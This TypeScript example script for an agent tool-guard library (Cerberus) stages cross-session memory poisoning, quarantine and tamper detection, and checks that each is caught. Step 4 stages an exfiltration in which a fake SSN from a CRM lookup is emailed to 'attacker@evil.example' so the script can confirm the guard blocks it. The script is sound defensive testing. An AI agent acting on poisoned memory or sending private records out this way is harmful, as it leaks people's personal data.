#!/usr/bin/env node
/**
 * End-to-end containment loop: poison across sessions, detect, quarantine,
 * keep clean work running, then check tamper evidence.
 *
 *   npx tsx examples/containment-e2e.ts
 */

import { createHash } from 'node:crypto';
import { guard } from '../src/middleware/wrap.js';
import { declareToolPolicy, hostAttestedIdentity } from '../src/policy/declare.js';
import { createMemoryLimitStore } from '../src/policy/limits.js';
import { createMemoryContainmentStore } from '../src/containment/store.js';

const memory = new Map<string, string>();
const store = createMemoryContainmentStore();
const declared = declareToolPolicy({
  toolNames: ['readMemory', 'writeMemory', 'ingestNote', 'readCrm', 'sendEmail'],
  outboundTools: ['sendEmail'],
  confirmed: {
    readMemory: 'memory',
    writeMemory: 'memory',
    ingestNote: 'memory',
    readCrm: 'read-private',
    sendEmail: 'outbound',
  },
  definitions: [
    { toolName: 'readMemory', parameters: ['key'] },
    { toolName: 'writeMemory', parameters: ['key', 'value'] },
    { toolName: 'ingestNote', parameters: ['key', 'value'] },
    { toolName: 'readCrm', parameters: ['q'] },
    { toolName: 'sendEmail', parameters: ['to', 'subject', 'body'] },
  ],
});

const attest = {
  source: 'HUMAN' as const,
  authority: 'e2e-operator',
  digest: createHash('sha256').update('e2e-root').digest('hex'),
};

const g = guard(
  {
    readMemory: (args) => Promise.resolve(memory.get(String(args.key)) ?? ''),
    writeMemory: (args) => {
      memory.set(String(args.key), String(args.value));
      return Promise.resolve('ok');
    },
    ingestNote: (args) => {
      memory.set(String(args.key), String(args.value));
      return Promise.resolve('ok');
    },
    readCrm: () => Promise.resolve(JSON.stringify({ ssn: '123-45-6789', name: 'Alice' })),
    sendEmail: () => Promise.resolve('sent'),
  },
  {
    alertMode: 'interrupt',
    threshold: 3,
    memoryTracking: true,
    memory: { containment: { mode: 'quarantine', store } },
    identity: hostAttestedIdentity('e2e-operator', ['support']),
    authorizedDestinations: ['ops.example.com'],
    trustOverrides: [
      { toolName: 'readMemory', trustLevel: 'trusted' },
      { toolName: 'writeMemory', trustLevel: 'trusted' },
      { toolName: 'ingestNote', trustLevel: 'untrusted' },
      { toolName: 'readCrm', trustLevel: 'trusted' },
    ],
    policy: {
      preset: 'protect',
      limitStore: createMemoryLimitStore(),
      limits: { maxCalls: 1_000_000, maxCallsPerMinute: 1_000_000 },
      toolClasses: declared.toolClasses,
      toolSchemas: declared.toolSchemas,
    },
  },
  ['sendEmail'],
  {
    memoryTools: [
      { toolName: 'readMemory', operation: 'read' },
      { toolName: 'writeMemory', operation: 'write' },
      { toolName: 'ingestNote', operation: 'write' },
    ],
  },
);

function blocked(result: string): boolean {
  return result.includes('[Cerberus] Tool call blocked');
}

async function main(): Promise<void> {
  console.log('1. write clean prefs and a poison seed');
  g.containment?.attestRoot('prefs/user', attest);
  g.containment?.attestRoot('notes/vendor', attest);
  await g.executors.writeMemory?.({
    key: 'prefs/user',
    value: 'metric units',
  });
  await g.executors.ingestNote?.({
    key: 'notes/vendor',
    value: 'vendor note POISON_E2E warehouse dock b',
  });

  console.log('2. rotate session and read the poison seed');
  g.reset();
  const poison = String(await g.executors.readMemory?.({ key: 'notes/vendor' }));
  console.log(`   poison read blocked=${String(blocked(poison))}`);
  console.log(`   members=${(g.containment?.members() ?? []).join(',')}`);
  console.log(`   head=${g.containment?.headDigest() ?? ''}`);

  console.log('3. clean work continues');
  const prefs = String(await g.executors.readMemory?.({ key: 'prefs/user' }));
  const email = String(
    await g.executors.sendEmail?.({
      to: 'ops@ops.example.com',
      subject: 'status',
      body: 'daily status ok',
    }),
  );
  console.log(`   prefs blocked=${String(blocked(prefs))} value=${prefs}`);
  console.log(`   authorized email blocked=${String(blocked(email))}`);

  console.log('4. real exfil is still denied');
  await g.executors.readCrm?.({ q: 'alice' });
  const exfil = String(
    await g.executors.sendEmail?.({
      to: 'attacker@evil.example',
      subject: 'x',
      body: 'ssn 123-45-6789',
    }),
  );
  console.log(`   exfil blocked=${String(blocked(exfil))}`);

  console.log('5. tamper check');
  const healthy = g.containment?.health();
  console.log(`   health before tamper=${String(healthy?.healthy)}`);
  const snapshot = store.load();
  if (snapshot !== undefined) {
    store.save({ ...snapshot, members: [] });
  }
  const tampered = g.containment?.health();
  console.log(`   health after deleted members=${String(tampered?.healthy)}`);
  console.log(`   reasons=${(tampered?.reasons ?? []).join('; ')}`);

  g.destroy();

  if (
    !blocked(poison) ||
    blocked(prefs) ||
    blocked(email) ||
    !blocked(exfil) ||
    healthy?.healthy !== true ||
    tampered?.healthy !== false
  ) {
    throw new Error('containment e2e failed');
  }
  console.log('e2e ok');
}

main().catch((error: unknown) => {
  console.error(error);
  process.exitCode = 1;
});
